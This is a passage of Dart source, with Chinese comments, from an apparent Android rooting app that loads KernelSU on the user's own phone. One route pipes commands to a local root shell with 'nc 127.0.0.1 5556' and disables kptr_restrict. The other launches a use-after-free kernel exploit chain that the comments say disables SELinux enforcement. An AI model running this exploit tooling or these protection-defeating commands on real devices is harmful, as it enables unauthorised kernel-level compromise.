      // 往半加载的 KSU 模块发 prctl 有可能把内核打崩（真机出现过早期 panic，等 [crash] 证实）
      final ks = await _ksuState();
      // 门控用 /proc/modules（有 kernelsu）而不是 /sys/module（后者在 KSU LKM 上可能是缺失的）
      final sysfsOk = (ks['SYSFS'] ?? '0') == '1' || (ks['MODCNT'] ?? '0') != '0';
      final tried = await ShizukuShell.run(
          'ls /data/local/tmp/rk/.ksud_tried_\$(cat /proc/sys/kernel/random/boot_id) 2>/dev/null');
      if (!sysfsOk) {
        _log('[ksu] 跳过用户态安装：/sys/module/kernelsu 不存在（模块没真正注册，戳它会崩）');
      } else if (tried.out.trim().isNotEmpty) {
        _log('[ksu] 本 boot 已试过 ksud 安装，跳过（避免重复戳内核）');
      } else {
        await ShizukuShell.run(
            'touch /data/local/tmp/rk/.ksud_tried_\$(cat /proc/sys/kernel/random/boot_id)');
        await _ksuUserspaceInstall();
      }
    }
    // 3) 还没有 su ⇒ 把 KernelSU 管理器**拉起来一次**
    //    su/ksud 是管理器在"检测到内核"之后才释放到 /data/adb/ksu/bin 的，没人打开它就一直空着。
    //    注意：这不是让它走"安装/修复"（那是解锁后改 boot.img 的注入流程，与本 LKM 路径无关）。
    if (await _ksuSuReady() == false) {
      final am = await ShizukuShell.run(
          'am start -n me.weishu.kernelsu/.ui.MainActivity 2>&1 '
          '|| monkey -p me.weishu.kernelsu -c android.intent.category.LAUNCHER 1 2>&1');
      _log('[ksu] su 尚未出现，已尝试拉起 KernelSU 管理器：'
          '${am.out.trim().split("\n").last}');
      for (var i = 0; i < 4; i++) {
        await _sleep(2000);
        final r = await ShizukuShell.run(
            'ls /data/adb/ksu/bin/su /system/bin/su 2>/dev/null | head -1');
        if (r.out.trim().isNotEmpty) {
          _log('[ksu] 管理器初始化完成，su 已就位：${r.out.trim()}');
          break;
        }
      }
      // 拉起后把界面收回去，别挡住用户
      await ShizukuShell.run('am force-stop me.weishu.kernelsu 2>/dev/null');
    }
    final st = await _ksuState();
    final modOk = (int.tryParse(st['MODCNT'] ?? '0') ?? 0) > 0;
    final sysfs = (st['SYSFS'] ?? '0') == '1';
    _log('[ksu] 模块状态：/proc/modules=${modOk ? "有 kernelsu" : "无"}'
        ' · /sys/module/kernelsu=${sysfs ? "存在" : "缺失"}'
        ' · su=${(st['SU'] ?? '').isEmpty ? "缺失" : st['SU']}'
        ' · /data/adb/ksu=${(st['KSUDIR'] ?? '0') == '1' ? "已初始化" : "未初始化"}');
    if (modOk && !sysfs) {
      // KernelSU LKM 在 init 末尾主动 `kobject_del(&THIS_MODULE->mkobj.kobj)` 隐藏自己
      // （kernel/core/init.c），所以 /sys/module/kernelsu 缺失是设计如此，不是 sysfs 注册失败；
      // dmesg 里可能出现的 "no symbol version/module_layout" 一类警告，也是官方模板
      // `__versions` 段为空（sh_size=0）的已知现象。最终以 su 是否可用为准。
      _log('[ksu] 注：/sys/module/kernelsu 不存在属正常（KSU LKM 主动 kobject_del 隐藏），'
          '最终以 su 是否可用为准');
    }
    await _diag('ksu');
    await _diagRoot('ksu');
  }

  Future<void> _run64560Ksu() async {
    _stage(StageId.ksu, StageStatus.running, detail: '等候选进程自加载…');
    // 首选：候选进程已拿到全 caps，自己在 post_root 里跑 ksupatch + ml2（不依赖 root shell）
    for (var i = 0; i < 12; i++) {
      final n = int.tryParse((await ShizukuShell.run(
                  'grep -c ^kernelsu /proc/modules 2>/dev/null'))
              .out
              .trim()) ??
          0;
      if (n > 0) {
        _log('[ksu] 候选进程已自行加载 kernelsu（无需 root shell）');
        final sc = await ShizukuShell.run(
            'cat $workDir/ksu_self.log 2>/dev/null | tail -6');
        if (sc.out.trim().isNotEmpty) _log(sc.all);
        await _afterKsuLoaded();
        _stage(StageId.ksu, StageStatus.ok, detail: 'kernelsu 已加载（自加载路径）');
        _advice();
        return;
      }
      if (i == 0) _log('[ksu] 等待候选自加载（最多 24s）…');
      await _sleep(2000);
    }
    // 回退：通过 5556 root shell（老路径）
    _stage(StageId.ksu, StageStatus.running, detail: '补丁 + 加载（root shell）…');
    phase = '加载 KernelSU';
    // 注意：ksupatch 的退出码 3 只表示"有 __kcfi_typeid_* 没在 kallsyms 里"（这些是模块自带的
    // 类型哈希，必须保留原值，不是错误）。所以这里不用 && 短路，仍然尝试加载并回报各自 RC。
    _log('[ksu] 模板：$ksuTemplateVersionLabel · $ksuTemplateSourceLabel · $ksuTemplateAssetName · '
        'sha256 ${ksuShortHash(ksuTemplateSha256)} · ml2 uargs: $kKsuLoadUargs');
    final slideHex = calib.textSlide.toRadixString(16);
    final cmd = 'cd $workDir; chmod 755 ksupatch ml2 ksu_template.ko; '
        // ① 常规：读 /proc/kallsyms 真地址（需要能读，通常 root）
        'echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null; '
        'rm -f ksu_run.ko; ./ksupatch ksu_template.ko ksu_run.ko; echo PATCH_RC=\$?; '
        // ② 兜底：离线符号表 + KASLR slide（不需要 root / 不需要 kptr_restrict）
        'if [ ! -s ksu_run.ko ]; then gzip -dc ksyms.bin.gz > /tmp/ksyms.txt; '
        './ksupatch ksu_template.ko ksu_run.ko --table /tmp/ksyms.txt --slide $slideHex; fi; '
        'echo PATCH_RC2=\$?; '
        './ml2 ksu_run.ko "$kKsuLoadUargs"; echo LOAD_RC=\$?; '
        'grep -c kernelsu /proc/modules; dmesg | grep -i kernelsu | tail -6';
    final r =
        await ShizukuShell.run('echo ${_shq(cmd)} | nc 127.0.0.1 5556 2>&1');
    _log(r.all);
    await _sleep(2000);
    final chk = await ShizukuShell.run('grep -c kernelsu /proc/modules');
    final n = int.tryParse(chk.out.trim()) ?? 0;
    if (n > 0) {
      await _afterKsuLoaded();
      _stage(StageId.ksu, StageStatus.ok, detail: 'kernelsu 已加载');
      _advice();
      return;
    }
    final pr = RegExp(r'PATCH_RC=(\d+)').firstMatch(r.out)?.group(1) ?? '?';
    final lr = RegExp(r'LOAD_RC=(\d+)').firstMatch(r.out)?.group(1) ?? '?';
    _stage(StageId.ksu, StageStatus.failed,
        detail: 'kernelsu 未加载（patch_rc=$pr load_rc=$lr）');
    lastError = 'KSU 加载失败：patch_rc=$pr load_rc=$lr（看日志 dmesg）';
    _advice();
  }

  /// 加载后核对**内核侧** KernelSU 版本/协议（`ksud debug info`；GET_INFO ioctl 的
  /// perm_check 是 always_allow，见 kernel/supercall/dispatch.c）。
  ///
  /// 先直接以 shell 执行（98260 的 ksud 在 /data/local/tmp 下可直接跑；64560 的
  /// /data/adb/ksud 通常 shell 进不去）；输出不可解析且给了 [suPath] 时再走 `su -c`。
  /// 不符/读不到都判失败并写 [lastError]。
  Future<bool> _verifyKsuKernel({required String ksudPath, String? suPath}) async {
    final expected = ksuAppVersionCode;
    if (expected == null) {
      lastError = '读不到 KernelSU 管理器 versionCode，无法核对内核侧 KernelSU 版本'
          '（先确认管理器已安装且能读到版本）';
      _log('[ksu] ✗ $lastError');
      return false;
    }
    final inner = '$ksudPath debug info 2>&1';
    var out = (await ShizukuShell.run(inner)).out.trim();
    var chk = checkKsuKernelInfo(out, expectedVersion: expected);
    if (!chk.ok && suPath != null && suPath.isNotEmpty) {
      final out2 =
          (await ShizukuShell.run('$suPath -c ${_shq(inner)}')).out.trim();
      final chk2 = checkKsuKernelInfo(out2, expectedVersion: expected);
      if ((chk.version == null && chk.uapiVersion == null) || chk2.ok) {
        out = out2;
        chk = chk2;
      }
    }
    _log('[ksu] 内核侧核对（$ksudPath debug info）：${out.isEmpty ? '(空)' : out.replaceAll('\n', ' · ')}');
    if (!chk.ok) {
      lastError = chk.detail;
      _log('[ksu] ✗ ${chk.detail}');
      return false;
    }
    _log('[ksu] ✓ ${chk.detail}');
    return true;
  }

  Future<void> _run64560Verify() async {
    _stage(StageId.verify, StageStatus.running, detail: 'su 验证…');
    phase = '验证 su';
    // su 不一定在 PATH：KernelSU 的 su 由管理器放到 /data/adb/ksu/bin，
    // 也有机型是 /system/xbin/su 或 /debug_ramdisk/su。逐个试，全部记录（排障用）。
    const cands = <String>[
      'su',
      '/system/bin/su',
      '/system/xbin/su',
      '/data/adb/ksu/bin/su',
      '/debug_ramdisk/su',
    ];
    String? hitPath;
    String? hitLine;
    for (final p in cands) {
      final r = await ShizukuShell.run('$p -c id 2>&1');
      final out = r.out.trim();
      final first = out.isEmpty ? '(空)' : out.split('\n').first;
      _log('[verify] $p → $first');
      if (RegExp(r'uid=0\(root\)').hasMatch(out) ||
          out.contains('u:r:ksu:s0')) {
        hitPath = p;
        hitLine = first;
        break;
      }
    }
    if (hitLine != null) {
      _log('[verify] su 可用（$hitPath）：$hitLine ⇒ 核对内核侧 KSU 版本/协议…');
      if (!await _verifyKsuKernel(
          ksudPath: '/data/adb/ksud', suPath: hitPath)) {
        _stage(StageId.verify, StageStatus.failed,
            detail: '内核侧 KSU 版本/协议核对失败');
        _advice();
        return;
      }
      _stage(StageId.verify, StageStatus.ok,
          detail: 'su 可用（$hitPath）· $hitLine');
      success = true;
      phase = '越狱成功';
      _log('[verify] 成功：$hitLine');
      await cleanupAfterSuccess();
      _log('[verify] 若 KernelSU 面板仍显示"未安装/未工作"，先对 KernelSU 清后台或用软重启，再打开它');
      _advice();
      return;
    }

    // 失败：把「模块是否在、管理器是否装、su 在哪、dmesg 说啥」一次性打进日志
    await _diag('verify-fail');
    await _diagRoot('verify-fail');
    final st = await _ksuState();
    final ksuLoaded = (int.tryParse(st['MODCNT'] ?? '0') ?? 0) > 0;
    final sysfs = (st['SYSFS'] ?? '0') == '1';
    final appInstalled = (int.tryParse(st['APP'] ?? '0') ?? 0) > 0;
    final dirExists = (st['KSUDIR'] ?? '0') == '1';
    _log(
        '[verify] 现场：kernelsu 模块=${ksuLoaded ? "有" : "无"} · sysfs=${sysfs ? "有" : "无"}'
        ' · 管理器=${appInstalled ? "已装${ksuAppVersion.isEmpty ? "" : " v$ksuAppVersion"}" : "未装"}'
        ' · /data/adb/ksu=${dirExists ? "已初始化" : "未初始化"}');

    String why;
    if (ksuLoaded && !dirExists) {
      why = 'KernelSU 模块已加载，但 /data/adb/ksu 不存在 ⇒ 管理器还没初始化。'
          'su/ksud 是管理器**检测到内核后**才释放到 /data/adb/ksu/bin 的：'
          '手动打开一次 KernelSU（不是点它的"安装"，那是解锁后改 boot.img 的注入流程），'
          '再回来重跑 ⑦⑧；若它打开后仍显示"未安装"，把本页日志发给作者（[diag-root] 里有内核镜像核对结果）';
    } else if (ksuLoaded && !appInstalled) {
      why = 'KernelSU 模块已加载，但没装 KernelSU 管理器 ⇒ 没有 su。装好管理器并打开一次，再重跑 ⑦⑧';
    } else if (!ksuLoaded) {
      why = 'su 不存在且 kernelsu 模块不在 /proc/modules ⇒ ⑦ 其实没成功，重跑 ⑦';
    } else {
      why = 'su 不存在（模块在、管理器在）：看日志 [diag-root:verify-fail] 的 dmesg KSU 行。'
          '若管理器${ksuAppVersion.isEmpty ? '' : ' v$ksuAppVersion'} 开了「限制 Shell 仅可通过 ADB 获取 Root」(shell_su_adb_only)，'
          'Shizuku 是脱离 adbd 的 shell 进程会被内核拒绝 ⇒ 关掉该开关再重跑'
          '（⑥ 回退路径会自动用 force_feature 把它强制关掉）';
    }
    _log('[verify] 失败原因判定：$why');
    _stage(StageId.verify, StageStatus.failed, detail: 'su 不存在');
    lastError = why;
    _advice();
  }

  // ---------------------------------------------------------------- 98260 路线（CVE-2026-98260，ONE_SHOT）
  //
  // 与 64560 的 8 阶段链是**两条独立路线**（选项里的「路线」可切换，默认 64560）。
  // 98260 的整链都在一次 rk98260 运行里完成（一发全链）：
  //   一次 UAF → uid0 + enforce=0 + cap_effective bit16(cap16) → 当场算 slide → kopatch
  //   → finit(module.ko) → finit(ksu_ready.ko) → ksud 子命令（KSU_MODE=install）→ su = u:r:ksu:s0
  // 详见 docs/06-cve-2026-98260-route.md 与 §176。

  /// 98260 路线主流程：env → uaf/cap16/ksu → verify
  Future<void> _run98260Flow() async {
    try {
      await _run98260Env();
    } catch (e, st) {
      _log('[98260 env] 异常: $e');
      _log('$st');
      _stage(StageId.env, StageStatus.failed, detail: '$e');
      lastError = '$e';
      return;
    }
    if (_stop || !statusOkOrSkipped(StageId.env)) return;
    try {
      await _run98260Chain();
    } catch (e, st) {
      _log('[98260] 异常: $e');
      _log('$st');
      _stage(StageId.uaf, StageStatus.failed, detail: '$e');
      lastError = '$e';
    }
  }

  /// 98260 的 env 阶段：Shizuku 授权 → 预检 → 内核兼容性 / 干净 boot 提示 → 部署 8 个资产
  Future<void> _run98260Env() async {
    _stage(StageId.env, StageStatus.running, detail: '检查 Shizuku…');
    await restoreLeftoverOptions();
    phase = '98260 环境检查';
    shizukuOk = await ShizukuShell.checkPermission();
    if (!shizukuOk) shizukuOk = await ShizukuShell.requestPermission();
    if (!shizukuOk) {
      _stage(StageId.env, StageStatus.failed, detail: 'Shizuku 未授权');
      lastError = 'Shizuku 未授权';
      _advice();
      _stop = true;
      return;
    }
    _log('[98260] Shizuku OK, boot_id=$bootId');

    _stage(StageId.env, StageStatus.running, detail: '预检（管理器 / 内核 / 干净 boot）…');
    await _preflight();
    if (_stop) return;

    final kr = await ShizukuShell.run('uname -r; getenforce; '
        'cut -d" " -f1 /proc/loadavg; '
        'grep -c "^kernelsu " /proc/modules 2>/dev/null');
    final lines = kr.out
        .split('\n')
        .map((e) => e.trim())
        .where((e) => e.isNotEmpty)
        .toList();
    final unameR = lines.isNotEmpty ? lines[0] : '';
    final enf = lines.length > 1 ? lines[1] : '';
    final load = lines.length > 2 ? lines[2] : '';
    final ksuLoaded = lines.length > 3 ? (int.tryParse(lines[3]) ?? 0) : 0;
    _log('[98260] 内核=$unameR · SELinux=$enf · load=$load · kernelsu=$ksuLoaded');

    // 兼容性：rk98260（rk98260）+ syms_61258.txt 是按 6.12.58 这个内核镜像编的
    if (lookupKernel(unameR) == null) {
      _stage(StageId.env, StageStatus.failed, detail: '不支持的内核 $unameR');
      lastError = '98260 路线只验证过 6.12.58-android16-6-g3a7ac1674240-abogki541502914 '
          '这个内核镜像（rk98260 / syms_61258 是按它编的）；本机 uname -r=$unameR 不在已验证清单里';
      _log('[98260] ✗ 不支持的内核：$unameR ⇒ 停止');
      _advice();
      _stop = true;
      return;
    }
    if (enf == 'Permissive') {
      _log('[98260] ⚠ SELinux=Permissive（上次运行残留）⇒ 98260 要求干净 boot，建议先正常重启再跑');
    }
    if ((num.tryParse(load) ?? 0) > 25) {
      _log('[98260] ⚠ load=$load 偏高（>25）⇒ 命中率会下降，建议重启后再跑（§176：干净 boot load ≤ 25）');
    }
    if (ksuLoaded > 0) {
      _log('[98260] ⚠ /proc/modules 里已有 kernelsu（本 boot 可能已跑过一次 98260 链）');
    }

    _stage(StageId.env, StageStatus.running, detail: '部署 98260 资产…');
    final ok = await _deploy98260Assets();
    if (!ok) return;
    _stage(StageId.env, StageStatus.ok,
        detail: '资产已部署 ${k98260Assets.length}/${k98260Assets.length} · '
            '内核 ${unameR.split('-').take(2).join('-')}');
    await _diag('env');
    _advice();
  }

  /// 部署 98260 的 9 个资产（§177：全部在 /data/local/tmp/rk/；已在位且 md5 一致就跳过写入）
  ///
  /// 新方向（PR #24）：KernelSU 相关资产跟本机管理器版本走：
  /// - `ksu-template.ko` ← 运行期解析的 LKM 模板（`ksuTemplateBytes`：缓存/上传；与管理器版本校验过）；
  /// - `syms_61258.txt` ← 运行期按模板 UND + 离线符号表生成（`ksuSymsText`；含 `_printk`）；
  /// - `ksud_kernelsu.manager` / `libadbroot.so` ← 从本机管理器 APK 现提取
  ///   （`lib/arm64-v8a/libksud.so`、`libadbroot.so`）；提取失败且管理器恰好是 v3.3.2 才回退内置 gz；
  /// - 其余（rk98260 / runner / kopatch / tiny / module.ko）仍是内置资产。
  Future<bool> _deploy98260Assets() async {
    final r = await ShizukuShell.run(
        'mkdir -p $workDir 2>/dev/null; chmod 755 $workDir 2>/dev/null; '
        'echo MKDIR_OK');
    if (!r.out.contains('MKDIR_OK')) {
      _stage(StageId.env, StageStatus.failed, detail: '目录不可写');
      lastError = '98260 资产目录不可写：$workDir';
      return false;
    }
    // 现有文件 md5（一次 shell；用来跳过重复写入，免得每次 7MB）。
    // ★ 只比大小不够：同大小不同内容（如 ml2 新旧构建都是 645760B）会被跳过。
    final paths = k98260Assets.map((a) => a.path).join(' ');
    final sz = await ShizukuShell.run(
        'for f in $paths; do echo "\$f=\$(md5sum \$f 2>/dev/null | cut -c1-32)"; done');
    final have = <String, String>{};
    for (final line in sz.out.split('\n')) {
      final i = line.lastIndexOf('=');
      if (i <= 0) continue;
      have[line.substring(0, i).trim()] = line.substring(i + 1).trim();
    }

    // 管理器 APK 现提取 ksud / libadbroot（正常路径就不部署内置的 3.3.2 兜底资产）
    final mgrLibsOk = await _deployKsuNativeLibsFromManagerApk();
    final allowBundledKsuFallback = ksuAppVersion == kKsuBundledTemplateVersion &&
        ksuAppVersionCode == kKsuBundledTemplateVersionCode;
    if (!mgrLibsOk) {
      if (allowBundledKsuFallback) {
        _log('[98260] ⚠ 管理器 APK 提取 ksud/libadbroot 失败 ⇒ 回退内置 v$kKsuBundledTemplateVersion 资产（管理器同版本）');
      } else {
        final msg =
            '无法从本机管理器 APK 提取 ksud/libadbroot，且内置兜底只适用于管理器 v$kKsuBundledTemplateVersion'
            '（$kKsuBundledTemplateVersionCode）——当前管理器 v$ksuAppVersion（${ksuAppVersionCode ?? '?'}）：'
            '请确认管理器已安装且 APK 可读后重试';
        _stage(StageId.env, StageStatus.failed, detail: 'ksud/libadbroot 提取失败');
        lastError = msg;
        _log('[98260] ✗ $msg');
        return false;
      }
    }

    for (final a in k98260Assets) {
      if (_stop) return false;
      final name = a.path.split('/').last;
      if (a.source == C98260AssetSource.managerApk && mgrLibsOk) {
        // 已由 _deployKsuNativeLibsFromManagerApk 直接写到设备路径
        continue;
      }
      try {
        Uint8List bytes;
        switch (a.source) {
          case C98260AssetSource.template:
            if (ksuTemplateBytes == null) {
              _stage(StageId.env, StageStatus.failed, detail: 'LKM 模板未就绪');
              lastError = 'LKM 模板未就绪（预检应已拦）：${ksuTemplateError ?? ''}';
              return false;
            }
            bytes = ksuTemplateBytes!;
            break;
          case C98260AssetSource.syms:
            if (ksuSymsText.trim().isEmpty) {
              _stage(StageId.env, StageStatus.failed, detail: 'syms 表未生成');
              lastError = 'syms 表未生成（98260 路线需要）：$ksuSymsProblem';
              return false;
            }
            bytes = Uint8List.fromList(utf8.encode(ksuSymsText));
            break;
          case C98260AssetSource.managerApk:
          case C98260AssetSource.bundled:
            final data = await rootBundle.load(a.asset);
            bytes = data.buffer.asUint8List();
            if (a.gz) bytes = Uint8List.fromList(gzip.decode(bytes));
            break;
        }
        if (a.uniqueModuleName) bytes = _uniqueModuleName(bytes);
        final kb = (bytes.length / 1024).toStringAsFixed(0);
        final wantMd5 = md5.convert(bytes).toString();
        final haveMd5 = have[a.path] ?? '';
        if (haveMd5 == wantMd5) {
          _log('[98260] $name 已存在且 md5 一致（${kb}KB）跳过写入');
          continue;
        }
        if (haveMd5.isNotEmpty) {
          _log('[98260] $name 内容有变化（md5 $haveMd5 → $wantMd5）⇒ 重写');
        }
        final w = await ShizukuShell.run(
          'cat > ${a.path} && chmod 755 ${a.path} && '
          'wc -c < ${a.path} && echo SIZE_END',
          stdin: bytes,
          timeoutMs: 300000,
        );
        final szm = RegExp(r'(\d+)\s*SIZE_END').firstMatch(w.out);
        final wroteOk = szm != null && int.tryParse(szm.group(1)!) == bytes.length;
        if (w.code != 0 || !wroteOk) {
          _stage(StageId.env, StageStatus.failed, detail: '写入 $name 失败');
          lastError = '写入 ${a.path} 失败：rc=${w.code} 期望 ${bytes.length}B '
              '实际 ${szm?.group(1) ?? '?'}B';
          _log('[98260] $name: rc=${w.code} 期望 ${bytes.length}B '
              '实际 ${szm?.group(1) ?? '?'}B ${w.all}');
          return false;
        }
        _log('[98260] $name ✓ (${kb}KB)');
      } catch (ex) {
        _stage(StageId.env, StageStatus.failed,
            detail: 'asset ${a.asset} 读取失败');
        _log('[98260] ${a.asset}: $ex');
        return false;
      }
    }
    return true;
  }

  /// 从本机 KernelSU 管理器 APK 现提取 `libksud.so` / `libadbroot.so` 到设备路径
  /// （`/data/local/tmp/rk/ksud_kernelsu.manager`、`libadbroot.so`）。
  ///
  /// 两种来源都试：① `$APK_DIR/lib/<abi>/libksud.so`（extractNativeLibs=true 的布局）；
  /// ② APK zip 里的 `lib/<abi>/libksud.so`（`unzip -l` 找条目 → `unzip -p` 解出）。
  /// 校验 ELF64 magic（`7f454c46`）+ 大小下限；不成功会删掉半截文件并返回 false。
  Future<bool> _deployKsuNativeLibsFromManagerApk() async {
    final apk = ksuApkPath;
    final cmd = 'A=${_shq(apk)}; '
        'if [ -z "\$A" ] || [ ! -f "\$A" ]; then A=\$(pm path me.weishu.kernelsu 2>/dev/null | head -1 | sed "s/^package://"); fi; '
        'B=\$(dirname "\$A"); L=""; '
        'for d in "\$B"/lib/*; do [ -f "\$d/libksud.so" ] && [ -f "\$d/libadbroot.so" ] && { L="\$d"; break; }; done; '
        'SRC=""; '
        'if [ -n "\$L" ]; then '
        '  cp -f "\$L/libksud.so" $k98260Ksud; cp -f "\$L/libadbroot.so" $k98260LibAdbRoot; SRC=libdir:\$L; '
        'else '
        '  E1=\$(unzip -l "\$A" 2>/dev/null | grep -oE "[^ ]*libksud[.]so\$" | head -1); '
        '  E2=\$(unzip -l "\$A" 2>/dev/null | grep -oE "[^ ]*libadbroot[.]so\$" | head -1); '
        '  if [ -n "\$E1" ] && [ -n "\$E2" ]; then '
        '    unzip -p "\$A" "\$E1" > $k98260Ksud 2>/dev/null; '
        '    unzip -p "\$A" "\$E2" > $k98260LibAdbRoot 2>/dev/null; '
        '    SRC=apk:\$E1; '
        '  fi; '
        'fi; '
        'chmod 755 $k98260Ksud $k98260LibAdbRoot 2>/dev/null; '
        'echo SRC=\$SRC; '
        'echo KSZ=\$(wc -c < $k98260Ksud 2>/dev/null); '
        'echo ASZ=\$(wc -c < $k98260LibAdbRoot 2>/dev/null); '
        'echo KMAG=\$(head -c 4 $k98260Ksud 2>/dev/null | od -An -tx1 2>/dev/null | tr -d " \\n"); '
        'echo AMAG=\$(head -c 4 $k98260LibAdbRoot 2>/dev/null | od -An -tx1 2>/dev/null | tr -d " \\n"); '
        'echo KMD5=\$(md5sum $k98260Ksud 2>/dev/null | cut -c1-32); '
        'echo AMD5=\$(md5sum $k98260LibAdbRoot 2>/dev/null | cut -c1-32)';
    final r = await ShizukuShell.run(cmd, timeoutMs: 60000);
    String g(String k) =>
        RegExp('^$k=(.*)\$', multiLine: true).firstMatch(r.out)?.group(1)?.trim() ??
        '';
    final src = g('SRC');
    final ksz = int.tryParse(g('KSZ')) ?? 0;
    final asz = int.tryParse(g('ASZ')) ?? 0;
    final kmag = g('KMAG').toLowerCase();
    final amag = g('AMAG').toLowerCase();
    final ok = src.isNotEmpty &&
        ksz > 200 * 1024 &&
        asz > 1024 &&
        kmag == '7f454c46' &&
        amag == '7f454c46';
    if (ok) {
      _log('[98260] ksud/libadbroot 已从管理器 APK 提取（$src · ksud ${(ksz / 1024).toStringAsFixed(0)}KB '
          'md5 ${g('KMD5')} · libadbroot ${asz}B md5 ${g('AMD5')}）');
      return true;
    }
    _log('[98260] ⚠ 管理器 APK 提取失败：src=${src.isEmpty ? '空' : src} ksz=$ksz asz=$asz '
        'kmag=${kmag.isEmpty ? '空' : kmag} amag=${amag.isEmpty ? '空' : amag} rc=${r.code} ${r.all.trim()}');
    await ShizukuShell.run('rm -f $k98260Ksud $k98260LibAdbRoot 2>/dev/null');
    return false;
  }

  /// 98260 的触发 + KSU + 验证（一次 rk98260 运行里全部完成）
  Future<void> _run98260Chain() async {
    // 若 uaf/cap16/ksu 已被「KernelSU 已加载」跳过（本 boot 已跑过），只做 su 验证
    if (_byId[StageId.uaf]?.status == StageStatus.skipped) {
      _log('[98260] 触发段已跳过（${skipReason[StageId.uaf] ?? 'KernelSU 已加载'}）⇒ 直接 su 验证');
      await _run98260Verify();
      return;
    }
    // 开跑温度写进 98260 日志（直读 sysfs，不 spawn）：事后可把命中率/panic 与开跑温度关联。
    // 温度闸已在共享预检 _preflight() 里统一做过（预检不通过不会走到这里）。
    final openTempMc = readTempMc();
    _log(format98260StartTempLog(openTempMc, zoneName: readTempZoneName()));
    if (openTempMc > 0) {
      health['T'] = '$openTempMc';
      notifyListeners();
    }
    // 参数（§177 env 定稿）：ksuEnabled（默认开；关 ⇒ KSU_ENABLE=0 跳过整个 KSU 段）
    //                      suEnabled（默认开；关 ⇒ SU_ENABLE=0：不做 su 验证 + ksud feature set su_compat 0）
    final p = Chain98260Params(
        ksuEnabled: optKsuEnable, suEnabled: optSuEnable);
    final tag = new98260Tag();
    tag98260 = tag;
    report98260 = null;
    _liveSig98260 = '';
    final cabPath = chain98260CabLog(tag);

    _stage(StageId.uaf, StageStatus.running,
        detail: '启动 rk98260（最多 ${p.attempts} 发 / ${p.mrTimeoutSec}s，ONE_SHOT）…');
    phase = '98260 触发 UAF（ONE_SHOT）';
    _log('[98260] 启动：TAG=$tag ATTEMPTS=${p.attempts} MR_TIMEOUT=${p.mrTimeoutSec} '
        'ONE_SHOT=1 CHAIN_CAP=0 STOP_ON_KSU=1 PURITY_MIN=0 FINIT_KO=$k98260FinitKo '
        'KSU_ENABLE=${p.ksuEnabled ? 1 : 0} SU_ENABLE=${p.suEnabled ? 1 : 0} '
        'KSU_FORCE_FEATURES=$kKsuForceFeatures');

    // 运行前一次性：点屏 / 保持常亮 / 压暗屏幕。
    // ★ 运行期间**不再** spawn 任何 shell（§176：外部进程分配会抢走刚 free 的目标页）。
    await ShizukuShell.run(_prepCmd());

    // 运行期间的进度：App 直接读设备日志（dart:io，不 spawn 进程），只做增量 tail。
    // 若 App 被 SELinux 挡住读不了 /data/local/tmp（EACCES），自动关闭实时刷新，结束后再解析。
    final live = _C98260LiveReader(
        cabPath: cabPath, ksuPath: k98260KsuLoadLog, finitPath: k98260FinitLog);

    final t0 = DateTime.now();
    // ★ §178：**不再 await ShizukuShell.run 的返回** —— 有 pending 僵尸时（修好的）rk98260
    //   打完 SUCCESS/FAIL 会**常驻 park**，启动命令直到 Shizuku 超时（mrTimeoutSec+180 = 33 分钟）
    //   才返回。完成判据改成 live reader（cab 读到 SUCCESS + ksu_load.log 全绿，或读到 FAIL）；
    //   ShizukuShell.run 的返回只当「进程已经退出」的额外信号。
    final launchFut = ShizukuShell.run(chain98260LaunchCmd(tag: tag),
        timeoutMs: (p.mrTimeoutSec + 180) * 1000);
    ShellResult? launchRes;
    var launchDone = false;
    launchFut.then((r) {
      launchRes = r;
      launchDone = true;
    });

    var why = '';
    DateTime? endSeenAt;
    while (true) {
      if (_stop || !running) {
        why = 'stop';
        break;
      }
      try {
        final rep = await live.poll();
        if (rep != null) {
          _apply98260Live(rep);
          if (rep.sawSuccessLine || rep.sawFailLine) {
            endSeenAt ??= DateTime.now();
          }
          if (is98260LiveFinished(rep,
              ksuEnabled: p.ksuEnabled,
              sinceSuccess: endSeenAt == null
                  ? Duration.zero
                  : DateTime.now().difference(endSeenAt))) {
            why = 'live';
            break;
          }
        }
      } on FileSystemException catch (e) {
        live.disable();
        if (!_liveWarned98260) {
          _liveWarned98260 = true;
          _log('[98260] App 无法直读设备日志（${e.message}）⇒ 运行期间不刷新进度，结束后再解析');
        }
      } catch (_) {}
      if (launchDone) {
        why = 'exit';
        break;
      }
      await Future<void>.delayed(const Duration(seconds: 2));
    }
    final el = DateTime.now().difference(t0).inSeconds;
    if (why == 'live') {
      _log('[98260] live reader 已读到结论（${el}s）⇒ 认定完成，不等 rk98260 主进程退出'
          '（§178：有 pending 僵尸时它会常驻 park）');
    } else if (why == 'exit') {
      final r = launchRes;
      if (r != null) {
        if (r.code == -9) {
          // §178：rc=-9 是 Shizuku 超时杀掉 shell 的返回。**绝不能 pkill rk98260**：
          // 成功时它是故意常驻 park 持有 pending 僵尸的，一杀僵尸交 init 收尸 ⇒ panic 重启。
          _log('[98260] 启动命令超时（rc=-9，${el}s）⇒ 保留 rk98260 不 pkill（§178）');
        }
        if (r.all.trim().isNotEmpty) {
          _log('[98260] shell rc=${r.code}（${el}s）：${r.all.trim()}');
        }
      }
    } else {
      _log('[98260] 已停止 · 不再等 rk98260 退出（§178）');
    }

    // 结束后（无竞态窗口）用 shell 拉全量三份日志再解析（含 App 直读失败的情形）
    final cab = (await ShizukuShell.run('cat $cabPath 2>/dev/null')).out;
    final ksu = (await ShizukuShell.run('cat $k98260KsuLoadLog 2>/dev/null')).out;
    final finit = (await ShizukuShell.run('cat $k98260FinitLog 2>/dev/null')).out;
    final rep = parse98260Logs(cabLog: cab, ksuLog: ksu, finitLog: finit);
    report98260 = rep;
    _log98260Highlights(rep, cab, ksu, finit);
    await _apply98260Result(rep);
  }

  /// 运行期间的实时进度（只更新 UI / 阶段 detail；最终判据在 _apply98260Result）
  void _apply98260Live(C98260Report rep) {
    report98260 = rep;
    final cur = _byId[StageId.uaf];
    final last = rep.attempts.isEmpty ? null : rep.attempts.last;
    if (cur != null && cur.status == StageStatus.running) {
      cur.detail = '第 ${rep.attempts.length}/${rep.attemptsMax} 发'
          '${last == null ? '' : ' · 本发 page_freed=${last.pageFreed ? 1 : 0}'}'
          ' · 命中 ${rep.hitCount} · cap16 ${rep.cap16Count}';
    }
    phase = '98260 运行中 · attempt ${rep.attempts.length}/${rep.attemptsMax}'
        '（命中 ${rep.hitCount} · cap16 ${rep.cap16Count}）';
    final sig = 'n=${rep.attempts.length} hit=${rep.hitCount} cap16=${rep.cap16Count} '
        'pend=${rep.pendingZombiePids.length} '
